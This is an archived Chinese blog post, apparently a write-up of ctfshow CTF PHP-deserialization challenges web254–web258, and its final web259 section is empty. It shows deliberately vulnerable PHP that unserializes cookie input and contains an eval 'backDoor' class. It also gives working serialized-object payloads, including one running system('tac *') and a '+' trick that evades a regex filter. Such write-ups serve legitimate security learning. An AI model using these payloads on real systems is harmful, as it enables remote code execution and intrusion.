---
title: ctfshow--php反序列化
author: piiick
blog_name: piiick的博客
blog_url: https://piiick.github.io/
source_url: https://piiick.github.io/2024/09/23/ctfshow--php%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96
published_at: '2024-09-22'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: CTFSHOW之php反序列化篇web25412345678910111213141516171819202122232425262728293031323334353637383940<?phpinclude('flag.php');class
  ctfShowUser{ public $username='xxxxx...
license: 版权归原作者所有
content_hash: sha256:aa6b4a1e22b5104d7a4c826039b851222cc59c9d7023ff8ed5b8b3ebf25aea26
---

> **原文标题**：ctfshow--php反序列化
> **作者 / 博客**：piiick（[piiick的博客](https://piiick.github.io/)）
> **原文链接**：<https://piiick.github.io/2024/09/23/ctfshow--php%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96>
> **发布日期**：2024-09-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# CTFSHOW之php反序列化篇

## web254

```php
<?php
include('flag.php');

class ctfShowUser{
    public $username='xxxxxx';
    public $password='xxxxxx';
    public $isVip=false;

    public function checkVip(){
        return $this->isVip;
    }
    public function login($u,$p){
        if($this->username===$u&&$this->password===$p){
            $this->isVip=true;
        }
        return $this->isVip;
    }
    public function vipOneKeyGetFlag(){
        if($this->isVip){
            global $flag;
            echo "your flag is ".$flag;
        }else{
            echo "no vip, no flag";
        }
    }
}

$username=$_GET['username'];
$password=$_GET['password'];

if(isset($username) && isset($password)){
    $user = new ctfShowUser();
    if($user->login($username,$password)){
        if($user->checkVip()){
            $user->vipOneKeyGetFlag();
        }
    }else{
        echo "no vip,no flag";
    }
}
```

```dts
payload:
?username=xxxxxx&password=xxxxxx
```

## web255

```php
<?php
include('flag.php');

class ctfShowUser{
    public $username='xxxxxx';
    public $password='xxxxxx';
    public $isVip=false;

    public function checkVip(){
        return $this->isVip;
    }
    public function login($u,$p){
        return $this->username===$u&&$this->password===$p;
    }
    public function vipOneKeyGetFlag(){
        if($this->isVip){
            global $flag;
            echo "your flag is ".$flag;
        }else{
            echo "no vip, no flag";
        }
    }
}

$username=$_GET['username'];
$password=$_GET['password'];

if(isset($username) && isset($password)){
    $user = unserialize($_COOKIE['user']);
    if($user->login($username,$password)){
        if($user->checkVip()){
            $user->vipOneKeyGetFlag();
        }
    }else{
        echo "no vip,no flag";
    }
}
```

```xquery
传入username和password的值为xxxxxx，cookie值为类ctfShowUser的对象，利用反序列化把$isvip改为true
cookie的值必须url编码
payload：
?username=xxxxxx&password=xxxxxx
cookie:O%3A11%3A%22ctfShowUser%22%3A1%3A%7Bs%3A5%3A%22isVip%22%3Bb%3A1%3B%7D
```

## web256

```php
 <?php
include('flag.php');

class ctfShowUser{
    public $username='xxxxxx';
    public $password='xxxxxx';
    public $isVip=false;

    public function checkVip(){
        return $this->isVip;
    }
    public function login($u,$p){
        return $this->username===$u&&$this->password===$p;
    }
    public function vipOneKeyGetFlag(){
        if($this->isVip){
            global $flag;
            if($this->username!==$this->password){
                    echo "your flag is ".$flag;
              }
        }else{
            echo "no vip, no flag";
        }
    }
}

$username=$_GET['username'];
$password=$_GET['password'];

if(isset($username) && isset($password)){
    $user = unserialize($_COOKIE['user']);
    if($user->login($username,$password)){
        if($user->checkVip()){
            $user->vipOneKeyGetFlag();
        }
    }else{
        echo "no vip,no flag";
    }
}
```

```llvm
这题先反序列化可以改username和passwod的值，最后username和password不相等就可以
payload:
?username=xxxxxx&password=xxxxxx1
cookie:user=O%3A11%3A%22ctfShowUser%22%3A3%3A%7Bs%3A8%3A%22username%22%3Bs%3A6%3A%22xxxxxx%22%3Bs%3A8%3A%22password%22%3Bs%3A7%3A%22xxxxxx1%22%3Bs%3A5%3A%22isVip%22%3Bb%3A1%3B%7D
```

## web257

```php
<?php
class ctfShowUser{
    private $username='xxxxxx';
    private $password='xxxxxx';
    private $isVip=false;
    private $class = 'info';

    public function __construct(){
        $this->class=new info();
    }
    public function login($u,$p){
        return $this->username===$u&&$this->password===$p;
    }
    public function __destruct(){
        $this->class->getInfo();
    }

}

class info{
    private $user='xxxxxx';
    public function getInfo(){
        return $this->user;
    }
}

class backDoor{
    private $code;
    public function getInfo(){
        eval($this->code);
    }
}

$username=$_GET['username'];
$password=$_GET['password'];

if(isset($username) && isset($password)){
    $user = unserialize($_COOKIE['user']);
    $user->login($username,$password);
}
```

```php
//payload:
<?php
class ctfShowUser{
    private $class = 'info';
    public function __construct(){
        $this->class=new backDoor();
    }
}
class backDoor{
    private $code = "system('tac *');";

}
$a = new ctfShowUser();
echo urlencode(serialize($a));
//利用construct魔术方法给class赋为backDoor的对象，backDoor对象里的code为我们想执行的命令。
//url里还要传入?username=xxxxxx&password=xxxxxx
```

## web258

```php
<?php
class ctfShowUser{
    public $username='xxxxxx';
    public $password='xxxxxx';
    public $isVip=false;
    public $class = 'info';

    public function __construct(){
        $this->class=new info();
    }
    public function login($u,$p){
        return $this->username===$u&&$this->password===$p;
    }
    public function __destruct(){
        $this->class->getInfo();
    }
}

class info{
    public $user='xxxxxx';
    public function getInfo(){
        return $this->user;
    }
}

class backDoor{
    public $code;
    public function getInfo(){
        eval($this->code);
    }
}
$username=$_GET['username'];
$password=$_GET['password'];

if(isset($username) && isset($password)){
    if(!preg_match('/[oc]:\d+:/i', $_COOKIE['user'])){
        $user = unserialize($_COOKIE['user']);
    }
    $user->login($username,$password);
}
```

```llvm
相比上题，类里面的属性变为public，传入的user会匹配”O:数字“，我们只需要在数字前加个+，url编码后为%2B
payload:
??username=xxxxxx&password=xxxxxx
cookie:user=O%3A%2B11%3A%22ctfShowUser%22%3A1%3A%7Bs%3A5%3A%22class%22%3BO%3A%2B8%3A%22backDoor%22%3A1%3A%7Bs%3A4%3A%22code%22%3Bs%3A16%3A%22system%28%27tac+%2A%27%29%3B%22%3B%7D%7D
```

## web259

```php

```

```

```
